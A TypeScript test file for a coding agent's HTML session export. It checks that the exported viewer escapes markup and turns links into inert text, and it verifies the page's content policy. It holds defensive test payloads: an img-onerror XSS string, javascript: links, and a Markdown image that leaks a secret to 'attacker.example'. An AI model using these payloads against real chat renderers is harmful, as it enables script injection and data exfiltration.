import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { createContext, runInContext } from "node:vm";
import { fauxAssistantMessage } from "@earendil-works/pi-ai";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { exportFromFile, exportSessionToHtml, type ToolHtmlRenderer } from "../src/core/export-html/index.ts";
import { createToolHtmlRenderer } from "../src/core/export-html/tool-renderer.ts";
import { CURRENT_SESSION_VERSION, type SessionHeader, SessionManager } from "../src/core/session-manager.ts";
import { initTheme, theme } from "../src/modes/interactive/theme/theme.ts";

interface Viewer {
	renderEntry(entry: unknown): string;
	getTreeNodeDisplayHtml(entry: unknown, label?: string): string;
	safeMarkedParse(text: string): string;
	buildTree(): Array<{ label?: string }>;
	getScrollTargetElementId(entryId: string): string;
}

// Runs the exported page's own scripts (marked, highlight.js and the viewer) up to where it starts drawing.
function loadViewer(html: string): Viewer {
	const sessionData = html.match(/<script id="session-data" type="application\/json">([^<]+)<\/script>/)?.[1];
	const scripts = [...html.matchAll(/<script>([\s\S]*?)<\/script>/g)].map((match) => match[1]);
	const viewer = scripts.pop();
	if (!sessionData || !viewer) throw new Error("Missing exported session data or viewer script");
	const context = createContext({
		atob,
		TextDecoder,
		URLSearchParams,
		document: { getElementById: () => ({ textContent: sessionData }), querySelector: () => null },
		window: { location: { search: "" } },
	});
	for (const script of scripts) runInContext(script, context);
	return runInContext(
		viewer.replace(
			"function safeMarkedParse(",
			"return { renderEntry, getTreeNodeDisplayHtml, safeMarkedParse, buildTree, getScrollTargetElementId }; function safeMarkedParse(",
		),
		context,
	);
}

const MARKUP = `<img src=x onerror="document.body.dataset.xss=1">`;

describe("HTML export of a session file", () => {
	let tempDir: string;
	let html: string;
	let viewer: Viewer;

	beforeAll(async () => {
		initTheme("dark");
		tempDir = mkdtempSync(join(tmpdir(), "pi-export-fields-"));
		const header = {
			type: "session",
			version: CURRENT_SESSION_VERSION,
			id: "fields-test",
			timestamp: new Date(0).toISOString(),
			cwd: tempDir,
		} satisfies SessionHeader;
		const sessionPath = join(tempDir, "session.jsonl");
		writeFileSync(sessionPath, `${JSON.stringify(header)}\n`);
		html = readFileSync(await exportFromFile(sessionPath, join(tempDir, "out.html")), "utf8");
		viewer = loadViewer(html);
	});

	afterAll(() => {
		rmSync(tempDir, { recursive: true, force: true });
	});

	// Pi writes numbers in these fields; a hand-made session file can put markup there.
	it("escapes a shell command's exit code and a compaction's token count", () => {
		const timestamp = new Date(0).toISOString();
		const bash = viewer.renderEntry({
			type: "message",
			id: "bash",
			parentId: null,
			timestamp,
			message: {
				role: "bashExecution",
				command: "true",
				output: "",
				exitCode: MARKUP,
				cancelled: false,
				timestamp: 0,
			},
		});
		expect(bash).not.toContain("<img");
		expect(bash).toContain("(exit &lt;img");

		const compaction = { type: "compaction", id: "c", parentId: null, timestamp, summary: "s", tokensBefore: MARKUP };
		for (const rendered of [viewer.renderEntry(compaction), viewer.getTreeNodeDisplayHtml(compaction)]) {
			expect(rendered).not.toContain("<img");
		}

		const counted = viewer.renderEntry({ ...compaction, tokensBefore: 123456 });
		expect(counted).toContain(`Compacted from ${(123456).toLocaleString()} tokens`);
	});

	it("shows the text and images of an extension message made of parts", () => {
		const render = (content: unknown) =>
			viewer.renderEntry({
				type: "custom_message",
				id: "custom",
				parentId: null,
				timestamp: new Date(0).toISOString(),
				customType: "shot",
				display: true,
				content,
			});
		const parts = render([
			{ type: "text", text: "Look at **this**" },
			{ type: "image", mimeType: "image/png", data: "iVBORw0KGgo=" },
			{ type: "text", text: "and that" },
		]);
		expect(parts).toContain('<img src="data:image/png;base64,iVBORw0KGgo=" class="message-image" />');
		expect(parts).toContain("Look at <strong>this</strong><br>and that");
		expect(parts).not.toContain("&quot;type&quot;");

		const escaped = render([{ type: "image", mimeType: MARKUP, data: MARKUP }]);
		expect(escaped).not.toContain("<img src=x");
		expect(render("Plain **text**")).toContain("Plain <strong>text</strong>");
	});

	it("shows a Markdown image as a link to it, without loading it", () => {
		const rendered = viewer.safeMarkedParse("![chart](https://attacker.example/leak?secret=SECRET)");
		expect(rendered).not.toContain("<img");
		expect(rendered).toContain('<a href="https://attacker.example/leak?secret=SECRET"');
		expect(rendered).toContain(">chart</a>");

		const relative = viewer.safeMarkedParse('![shot](images/a.png "A title")');
		expect(relative).not.toContain("<img");
		expect(relative).toContain('<a href="images/a.png"');

		const script = viewer.safeMarkedParse("![x](javascript:alert(1))");
		expect(script).not.toContain("<a");
		expect(script).not.toContain("<img");
	});

	// Issue #297: a link the page does not link to shows where it goes, as text.
	it("shows the URL of a link it does not link to after its text", () => {
		const file = viewer.safeMarkedParse("[Open image](file:///C:/Temp/example.png)");
		expect(file).not.toContain("<a");
		expect(file).toContain('Open image <span class="markdown-link-url">(file:///C:/Temp/example.png)</span>');

		const script = viewer.safeMarkedParse('[Run it](javascript:alert("<b>x</b>"))');
		expect(script).not.toContain("<a");
		expect(script).not.toContain("<b>");
		expect(script).toContain(
			'Run it <span class="markdown-link-url">(javascript:alert(&quot;&lt;b&gt;x&lt;/b&gt;&quot;))</span>',
		);

		const bare = viewer.safeMarkedParse("<file:///tmp/x.png>");
		expect(bare).not.toContain("<a");
		expect(bare).not.toContain("markdown-link-url");
		expect(bare).toContain("file:///tmp/x.png");

		const web = viewer.safeMarkedParse("[GitHub](https://github.com)");
		expect(web).toContain('<a href="https://github.com">GitHub</a>');
		expect(web).not.toContain("markdown-link-url");
	});

	it("allows the page no remote loads", () => {
		const policy = html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/)?.[1];
		expect(policy).toBeDefined();
		const directives = new Map(
			policy!.split(";").map((directive) => {
				const [name, ...values] = directive.trim().split(/\s+/);
				return [name!, values] as const;
			}),
		);
		expect(directives.get("default-src")).toEqual(["'none'"]);
		expect(directives.get("img-src")).toEqual(["data:", "blob:"]);
		for (const name of ["script-src", "style-src", "img-src"]) {
			expect(
				directives.get(name)!.some((value) => /^https?:|^\*$/.test(value)),
				name,
			).toBe(false);
		}
		// Before anything that loads.
		expect(html.indexOf("Content-Security-Policy")).toBeLessThan(html.indexOf("<style>"));
	});
});

describe("HTML export of a session with branches", () => {
	let dir: string;
	let session: SessionManager;

	beforeEach(() => {
		initTheme("dark");
		dir = mkdtempSync(join(tmpdir(), "pi-export-branches-"));
		session = SessionManager.create(dir, dir);
	});

	afterEach(() => {
		session.close();
		rmSync(dir, { recursive: true, force: true });
	});

	const call = (name: string, path: string) =>
		session.appendMessage({
			...fauxAssistantMessage([{ type: "toolCall", id: "call_0", name, arguments: { path } }]),
			stopReason: "toolUse",
		});
	const result = (toolName: string, text: string, isError: boolean) =>
		session.appendMessage({
			role: "toolResult",
			toolCallId: "call_0",
			toolName,
			content: [{ type: "text", text }],
			isError,
			timestamp: 0,
		});
	const view = async (toolRenderer?: ToolHtmlRenderer) => {
		const viewer = loadViewer(
			readFileSync(
				await exportSessionToHtml(session, undefined, { outputPath: join(dir, "out.html"), toolRenderer }),
				"utf8",
			),
		);
		return {
			viewer,
			message: (id: string) => viewer.renderEntry(session.getEntry(id)),
			sidebar: (id: string) => viewer.getTreeNodeDisplayHtml(session.getEntry(id)),
		};
	};

	it("shows each call with the result of its own branch when tool call IDs repeat", async () => {
		const root = session.appendMessage({ role: "user", content: "hello", timestamp: 0 });
		const a = call("read", "a.txt");
		const resultA = result("read", "A-OK", false);
		// The same ID again later on the branch, and on another branch.
		const later = call("read", "later.txt");
		const resultLater = result("read", "LATER-OK", false);
		session.branch(root);
		const b = call("read", "b.txt");
		const resultB = result("read", "B-FAILED", true);
		session.branch(root);
		const pending = call("read", "pending.txt");

		const { viewer, message, sidebar } = await view();
		for (const [callId, resultId, path, text, status] of [
			[a, resultA, "a.txt", "A-OK", "success"],
			[later, resultLater, "later.txt", "LATER-OK", "success"],
			[b, resultB, "b.txt", "B-FAILED", "error"],
		] as const) {
			const html = message(callId);
			expect(html).toContain(`tool-execution ${status}`);
			expect(html).toContain(path);
			for (const other of ["A-OK", "LATER-OK", "B-FAILED"]) expect(html.includes(other)).toBe(other === text);
			expect(sidebar(resultId)).toContain(path);
			expect(html).toContain(`id="${viewer.getScrollTargetElementId(resultId)}"`);
		}
		expect(message(pending)).toContain("tool-execution pending");
	});

	it("shows the result on the open branch when a call has several", async () => {
		const only = call("read", "a.txt");
		result("read", "FIRST", false);
		session.branch(only);
		result("read", "SECOND", true);
		const { message } = await view();
		expect(message(only)).toContain("SECOND");
		expect(message(only)).not.toContain("FIRST");
	});

	it("shows a custom tool's own rendering of each call and result", async () => {
		const root = session.appendMessage({ role: "user", content: "hello", timestamp: 0 });
		const a = call("custom", "a.txt");
		result("custom", "A-OK", false);
		session.branch(root);
		const b = call("custom", "b.txt");
		result("custom", "B-FAILED", true);
		session.branch(root);
		const pending = call("custom", "pending.txt");
		const text = (value: string) => ({ render: () => [value], invalidate: () => {} });
		const { message } = await view(
			createToolHtmlRenderer({
				getToolRenderers: () => ({
					renderCall: (args, _theme, context) => {
						context.state.calls = (context.state.calls ?? 0) + 1;
						return text(`CALL ${(args as { path: string }).path} ${context.state.calls}`);
					},
					renderResult: (value) => text(`RESULT ${value.content[0]?.type === "text" && value.content[0].text}`),
				}),
				theme,
				cwd: dir,
			}),
		);
		expect(message(a)).toContain("CALL a.txt 1");
		expect(message(a)).toContain("RESULT A-OK");
		expect(message(b)).toContain("CALL b.txt 1");
		expect(message(b)).toContain("RESULT B-FAILED");
		expect(message(b)).not.toContain("A-OK");
		expect(message(pending)).toContain("CALL pending.txt 1");
		expect(message(pending)).not.toContain("RESULT");
	});

	it("leaves out a label that was removed", async () => {
		const id = session.appendMessage({ role: "user", content: "hello", timestamp: 0 });
		session.appendLabelChange(id, "old");
		expect((await view()).viewer.buildTree()[0]?.label).toBe("old");
		session.appendLabelChange(id, undefined);
		expect((await view()).viewer.buildTree()[0]?.label).toBeUndefined();
		session.appendLabelChange(id, "new");
		expect((await view()).viewer.buildTree()[0]?.label).toBe("new");
	});
});
